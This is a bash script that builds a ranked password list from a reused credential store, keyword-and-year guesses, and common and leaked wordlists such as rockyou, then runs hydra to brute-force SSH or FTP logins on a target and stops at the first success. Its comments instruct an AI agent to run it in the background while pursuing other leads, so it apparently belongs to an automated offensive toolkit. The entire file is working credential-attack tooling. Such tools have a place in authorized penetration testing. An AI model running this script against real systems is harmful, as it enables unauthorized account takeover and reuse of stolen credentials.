#!/usr/bin/env bash
# credential-spray: assemble a priority password file and run hydra -f (stop on first hit).
#
# BACKGROUND-FIRST: this script blocks until hydra finishes. Launch it via the
# run_in_background tool and keep exploring other leads; collect the hit from the
# log when notified. Do NOT foreground-block waiting for it.
#
# Usage:
#   spray.sh <ssh|ftp> <target> [--user U | --userfile F] [--keyword K ...]
#            [--year-min N] [--year-max N] [--dry-run] [-- <extra hydra args>]
#
# Priority order written into the passfile (hydra reads it top-down, -f stops on hit):
#   1. $DSH_CREDS_FILE secrets (reused credential store)   2. keyword x year candidates
#   3. enterprise-weak-passwords.txt   4. SecLists xato-1000 / 10k-most-common / full rockyou (fallback)
set -euo pipefail

here="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
wl="${REDX_WORDLISTS_DIR:-$here/../../../tools/wordlists}"
seclists="$wl/SecLists/Passwords"

service="${1:?service required: ssh|ftp}"; target="${2:?target host required}"; shift 2
user=""; userfile=""; keywords=(); year_min="2020"; year_max="$(( $(date +%Y) + 1 ))"; dry=0; passfile_only=0; extra=()
while [[ $# -gt 0 ]]; do
  case "$1" in
    --user) user="$2"; shift 2;;
    --userfile) userfile="$2"; shift 2;;
    --keyword) keywords+=("$2"); shift 2;;
    --year-min) year_min="$2"; shift 2;;
    --year-max) year_max="$2"; shift 2;;
    --passfile-only) passfile_only=1; shift;;
    --dry-run) dry=1; shift;;
    --) shift; extra=("$@"); break;;
    *) echo "unknown arg: $1" >&2; exit 2;;
  esac
done
[[ -n "$user" || -n "$userfile" ]] || user="admin"

slug="$(printf '%s' "$target" | sed -E 's#[^A-Za-z0-9._-]+#_#g; s#^_+|_+$##g')"
[[ -n "$slug" ]] || slug="target"
passfile="$(pwd)/.spray-pass.${service}.${slug}.txt"
hitfile="$(pwd)/.spray-hit.${service}.${slug}.txt"
: > "$passfile"
: > "$hitfile"
# 1. reused credential store (secret part after user:)
[[ -n "${DSH_CREDS_FILE:-}" && -f "${DSH_CREDS_FILE:-}" ]] && awk -F: '{ sub(/\r$/, ""); if (NF >= 2) { sub(/^[^:]*:/, ""); if (length) print } else if (length) print }' "$DSH_CREDS_FILE" >> "$passfile"
# 2. keyword x year & pairwise cross-combination candidates
if [[ ${#keywords[@]} -gt 0 ]]; then
  kw_args=(); for k in "${keywords[@]}"; do kw_args+=(--keyword "$k"); done
  python3 -I "$here/gen_candidates.py" "${kw_args[@]}" --year-min "$year_min" --year-max "$year_max" >> "$passfile"
fi
# 3. generic enterprise weak passwords + SecLists small top lists
[[ -f "$wl/enterprise-weak-passwords.txt" ]] && cat "$wl/enterprise-weak-passwords.txt" >> "$passfile"
for f in "$seclists/Common-Credentials/xato-net-10-million-passwords-1000.txt" \
         "$seclists/Common-Credentials/10k-most-common.txt"; do
  [[ -f "$f" ]] && cat "$f" >> "$passfile"
done
awk '!seen[$0]++' "$passfile" > "$passfile.tmp" && mv "$passfile.tmp" "$passfile"

rockyou="$seclists/Leaked-Databases/rockyou.txt"
echo "[credential-spray] stage1 passfile=$passfile lines=$(wc -l < "$passfile")" >&2
if [[ "$passfile_only" == "1" ]]; then
  echo "$passfile"
  exit 0
fi

ulist=(); [[ -n "$userfile" ]] && ulist=(-L "$userfile") || ulist=(-l "$user")
cmd1=(hydra -f -t 4 -o "$hitfile" "${ulist[@]}" -P "$passfile" ${extra[@]+"${extra[@]}"} "$service://$target")
cmd2=(hydra -f -t 4 -o "$hitfile" "${ulist[@]}" -P "$rockyou" ${extra[@]+"${extra[@]}"} "$service://$target")
echo "[credential-spray] stage1: ${cmd1[*]}" >&2
[[ -f "$rockyou" ]] && echo "[credential-spray] stage2 (fallback in-place): ${cmd2[*]}" >&2
if [[ "$dry" == "1" ]]; then echo "[dry-run] not executing" >&2; exit 0; fi
command -v hydra >/dev/null || { echo "hydra not installed; install it or run with --dry-run" >&2; exit 127; }
"${cmd1[@]}" || true
if [[ -s "$hitfile" ]]; then
  cat "$hitfile"
  exit 0
fi
if [[ -f "$rockyou" ]]; then
  echo "[credential-spray] stage1 missed; running stage2 fallback on $rockyou" >&2
  exec "${cmd2[@]}"
fi
